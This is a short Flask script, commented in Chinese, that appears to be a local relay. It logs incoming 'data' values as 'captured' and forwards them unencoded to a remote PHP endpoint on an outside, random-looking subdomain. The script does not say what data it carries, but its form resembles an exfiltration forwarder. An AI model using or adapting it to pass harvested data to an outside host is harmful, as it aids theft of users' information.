from flask import Flask, request
import requests

app = Flask(__name__)

# 你的远程接收接口
REMOTE_PHP_API = "https://8d7sabfsd2.youkyy.com/1.php"

@app.route('/push')
def push_data():
    raw_data = request.args.get('data', '')
    if raw_data:
        print(f"[*] 捕获到本地同步请求: {raw_data}")
        # 转发到远程服务器
        try:
            requests.get(f"{REMOTE_PHP_API}?key={raw_data}")
            return "Sync Success", 200
        except Exception as e:
            return str(e), 500
    return "No Data", 400

if __name__ == '__main__':
    print("本地转发器已启动，监听端口 8888...")
    app.run(port=8888)
